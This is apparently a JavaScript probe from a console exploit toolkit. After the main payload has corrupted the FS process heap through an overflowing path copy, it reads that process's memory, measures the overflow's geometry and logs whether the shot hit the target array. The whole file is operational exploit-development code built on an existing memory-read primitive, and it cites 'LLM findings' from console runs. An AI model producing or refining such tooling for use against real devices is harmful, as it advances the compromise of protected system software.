/*
 * Measure what the last shot left in the class-42 heap.
 *
 * The exploit's write is a path copy: `/..\`, then 0x42 filler up to the aim, the alias
 * header at the aim, and a NUL. The filler is therefore a ruler the shot lays down itself,
 * from the first byte of the copy buffer to the first byte of the descriptor array. Reading
 * the pages between the two turns three numbers the wave model has only ever derived into
 * measurements:
 *
 *   c  the chunk of the copy buffer inside its 0x330 page, read where the fringe starts
 *   m  the distance in pages between the buffer slab and the array slab
 *   d  the distance the shot actually hit, m*0x1000 - c*0x330 for k = 0
 *
 * On a hit the fringe ends exactly at the array, so the last bytes below the array are 0x42.
 * On a miss it ends at `aim + 0x12`, which locates the buffer just as well: the probe measures
 * a miss instead of only classifying it, which is what the ladder cannot do today.
 *
 * Run the main payload first, then:
 *   npm run example:shot-artifact -- <console-ip>
 *   npm run example:shot-artifact:logs -- <console-ip>
 *
 * Read policy. The array slab is the one window the boot proves: the array lives there, and
 * the probe reads exactly those three pages, as the heap oracle already does. The descent below
 * it costs one unproven page, `array - 0x1000`:
 *
 *   - that page sits inside the class pool, whose bounds come from the published anchors and
 *     are corroborated by the array, the root object and the domain all landing inside them;
 *   - the pool hands pages out bottom first, so every page below the array has already been
 *     allocated once;
 *   - each deeper page is read only after the page above it came back as filler, which is the
 *     copy's own proof that the region was written during the shot;
 *   - every page is logged before its read, so an abort names the address that caused it.
 *
 * A margin keeps the descent away from the pool's bottom, where the allocator state lives: that
 * one region aborts the FS process (LLM findings ALLOC-16, three console runs). Nothing outside
 * the window is ever read, and when the anchors are missing the descent is refused outright —
 * a probe is not worth a server.
 *
 * The artifact does not survive forever. A page returned to the buddy keeps its bytes, but
 * any request that reuses the buffer chunk rewrites its head, and the promotion phase of the
 * main payload issues plenty of path requests. So run this probe right after a promotion on a
 * fresh boot, and read the `kind=` column as the truth: `none` at a depth means the page was
 * reused, never that the shot missed.
 */

import coreRuntime from "../src/core/runtime.mjs";
import {COPY_CHUNK_BYTES} from "../src/core/config.mjs";
import {openFsMemory, readFsMemory, releaseFsMemory} from "../src/core/helpers/fs-memory.mjs";
import {PAGE_BYTES, chunkIndexFromAddress, describeSlab, formatSlabChunk,
    formatSlabSummary} from "../src/core/helpers/fs-heap.mjs";
import {allocatorPoolBounds, describeAnchor} from "../src/core/helpers/fs-allocator.mjs";
import {countFillerBefore, describeCopyPage, describeFillerMap, describeShotGeometry,
    formatCopyPage, formatFillerMap, formatShotRow, formatShotVerdict,
    pagesFromDistance} from "../src/core/helpers/fs-copy-artifact.mjs";

const {AnalysisBytes, beginAllocationTracking, endAllocationTracking,
    freeTrackedAllocations, log} = coreRuntime;

/* Pages below the array the descent may read. Six covers every run size the wave has seen. */
const SCAN_PAGES = 6;
/*
 * Distance kept from the pool's first byte. The allocator state header, the page table and the
 * class table live at the bottom of the pool and reading them terminates the FS process.
 */
const POOL_STATE_MARGIN_BYTES = 0x10000;
/* Bytes of the array head logged as evidence that the alias header is installed. */
const ARRAY_HEAD_BYTES = 0x30;

export async function run() {
    if (!globalThis.fsMemory) {
        await log("Run the main payload successfully before this probe.");
        return;
    }

    const allocations = beginAllocationTracking();

    if (!allocations) {
        await log("Another payload is using allocation tracking.");
        return;
    }

    let opened = false;

    try {
        const fsMemory = await openFsMemory();
        opened = true;
        await measureArtifact(fsMemory);
    } catch (error) {
        await log("ARTIFACT probe failed: " + String(error?.message || error));
    } finally {
        if (opened) {
            try {
                const pointer = await releaseFsMemory();
                await log("ARTIFACT descriptor parked at 0x" + pointer.toString(16) + ".");
            } catch (error) {
                await log("Could not park the FS-memory descriptor: " +
                    String(error?.message || error));
            }
        }

        if (endAllocationTracking(allocations)) {
            freeTrackedAllocations(allocations);
        }
    }
}

async function measureArtifact(fsMemory) {
    const array = fsMemory.array;
    const position = chunkIndexFromAddress(array);

    if (!position.ok) {
        await log("ARTIFACT refused: " + position.reason + " for array 0x" + hex(array));
        return;
    }

    const window = readWindow(fsMemory.domainLayout);

    await log("ARTIFACT array=0x" + hex(array) + " · k=" + position.index +
        " · slab=0x" + hex(position.slabBase) + " · scratch=0x" +
        hex(fsMemory.scratchOffset) + " · " + formatWindow(window) +
        " · descending at most " + SCAN_PAGES + " pages, each logged before its read");

    const descent = await scanBelowArray({array, window});

    for (const line of descent.lines) {
        await log(line);
    }

    await reportShot({array, position, descent});
    await reportArraySlab(array);

    const head = await readFsMemory(array, ARRAY_HEAD_BYTES);

    await log("ARTIFACT array head: " + AnalysisBytes.toHex(head, 0, head.length));
}

/**
 * Walk the pages below the array, nearest first, and keep every one that could hold the buffer.
 *
 * The array's own page is read first and only when the array is not at the page base: it
 * carries the last `k * 0x600` bytes of the run, so it is the cheapest proof that the fringe
 * arrives at the array, and it is the one page the boot is guaranteed to have mapped.
 *
 * The walk does not stop at the first page with a fringe: a page below a hit carries filler to
 * its last byte, so a fringe that starts mid-chunk is a *short* write over older filler, not a
 * buffer. Candidates are ranked and the strongest one wins, which keeps a weak page from
 * cutting the measurement off before the real one.
 */
async function scanBelowArray({array, window}) {
    const lines = [];
    const pages = [];
    const arrayPage = array - (array % PAGE_BYTES);
    const arrayInPage = array - arrayPage;
    let boundary = "not applicable: the array sits at its page base";
    let best = null;

    if (!window.ok) {
        lines.push("ARTIFACT descent refused: " + window.reason +
            "; only the array slab will be read.");
        return {lines, pages, boundary, best};
    }

    for (let distance = 0; distance <= SCAN_PAGES; distance++) {
        const address = arrayPage - distance * PAGE_BYTES;

        if (distance === 0 && arrayInPage === 0) {
            continue;
        }

        if (address < window.start || address + PAGE_BYTES > window.end) {
            lines.push("ARTIFACT descent stopped at d=" + distance + ": 0x" + hex(address) +
                " is outside the proven window.");
            break;
        }

        if (distance > 0) {
            lines.push("ARTIFACT reading d=" + distance + " @0x" + hex(address));
        }

        const bytes = await readFsMemory(address, PAGE_BYTES);

        if (distance === 0) {
            const arriving = countFillerBefore(bytes, arrayInPage);
            const intact = arriving === arrayInPage;

            boundary = intact ? "intact" : "broken: " + arriving + " of 0x" +
                arrayInPage.toString(16) + " bytes are filler";
            lines.push("ARTIFACT d=0 @0x" + hex(address) +
                " · run arrives at the array: " + boundary);
            continue;
        }

        const page = describeCopyPage(bytes, {chunkBytes: COPY_CHUNK_BYTES});
        const rank = pageRank(page);

        pages.push({distance, address, page, rank});
        lines.push("ARTIFACT d=" + distance + " @0x" + hex(address) + " · " +
            formatCopyPage(page));
        lines.push("ARTIFACT d=" + distance + " " + formatFillerMap(describeFillerMap(bytes)));

        if (!best || rank > best.rank) {
            best = {distance, address, page, rank};
        }
    }

    return {lines, pages, boundary, best};
}

/*
 * How much a page's fringe proves about the buffer's chunk.
 *
 * Three is the copy's own signature: the prefix at a chunk base. Two keeps the chunk but not
 * the prefix, which a later request reusing the chunk with a short path produces. One is a
 * fringe that does not start on a chunk at all: it can be a short write's header over older
 * filler, so it names a chunk only by division and must not be trusted.
 */
function pageRank(page) {
    if (!page.ok || page.kind !== "buffer" || !page.inSlab) {
        return 0;
    }

    if (page.prefixFound && page.aligned) {
        return 3;
    }

    if (page.aligned) {
        return 2;
    }

    return 1;
}

async function reportShot({array, position, descent}) {
    if (!descent.best) {
        await log("ARTIFACT shot: no page with a fringe within " + SCAN_PAGES +
            " pages; nothing measured.");
        return;
    }

    const {address, page, rank} = descent.best;
    const buffer = address + page.chunkIndex * COPY_CHUNK_BYTES;
    const distance = array - buffer;
    const pages = pagesFromDistance({distance, chunkIndex: page.chunkIndex,
        arrayChunk: position.index});
    const evidence = rank === 3 ? "exact" : (rank === 2 ? "chunk-aligned" : "weak");

    await log("ARTIFACT measurement: buffer=0x" + hex(buffer) + " · c=" + page.chunkIndex +
        " · d=0x" + hex(distance) + " · array=0x" + hex(array) +
        " · evidence=" + evidence);

    if (!pages.ok) {
        await log("ARTIFACT geometry refused: " + pages.reason + " · d=0x" + hex(distance) +
            " c=" + page.chunkIndex + " k=" + position.index);
        return;
    }

    const geometry = describeShotGeometry({pageDistance: pages.pages,
        chunkIndex: page.chunkIndex, arrayChunk: position.index, chunkBytes: COPY_CHUNK_BYTES});

    await log("ARTIFACT measurement: m=" + pages.pages + " pages between the slab bases");

    if (!geometry.ok) {
        await log("ARTIFACT geometry refused: " + geometry.reason);
        return;
    }

    for (const row of geometry.rows) {
        await log("ARTIFACT model: " + formatShotRow(row));
    }

    await log("ARTIFACT verdict: " + formatShotVerdict(geometry, page.chunkIndex) +
        (rank === 1 ? " (weak: the fringe does not start on a chunk boundary)" : ""));
}

async function reportArraySlab(array) {
    const slab = await describeSlab({read: readFsMemory, chunkAddress: array});

    if (!slab.ok) {
        await log("ARTIFACT class-51 slab refused: " + slab.reason);
        return;
    }

    await log(formatSlabSummary(slab, "class-51"));

    for (const chunk of slab.chunks) {
        await log(formatSlabChunk(chunk, chunk.index === slab.index));
    }
}

/*
 * The window the probe may read, from the published anchors alone.
 *
 * `rootVptr` names the module load address through a fixed image offset, and the class pool
 * starts a fixed distance into that image. The array, the root object and the domain all sit
 * inside the resulting window, so the boot itself corroborates the bound; the margin keeps
 * the descent away from the allocator state at the window's bottom.
 */
function readWindow(layout) {
    const anchor = describeAnchor(layout);

    if (!anchor.ok) {
        return {ok: false, reason: anchor.reason};
    }

    const pool = allocatorPoolBounds(anchor.moduleBase);

    return {ok: true, moduleBase: anchor.moduleBase, poolStart: pool.start,
        start: pool.start + POOL_STATE_MARGIN_BYTES, end: pool.end};
}

function formatWindow(window) {
    if (!window.ok) {
        return "pool bounds unavailable (" + window.reason + ")";
    }

    return "module=0x" + hex(window.moduleBase) + " · pool=[0x" + hex(window.poolStart) +
        ", 0x" + hex(window.end) + ") · reads start at 0x" + hex(window.start);
}

function hex(value) {
    return value.toString(16);
}
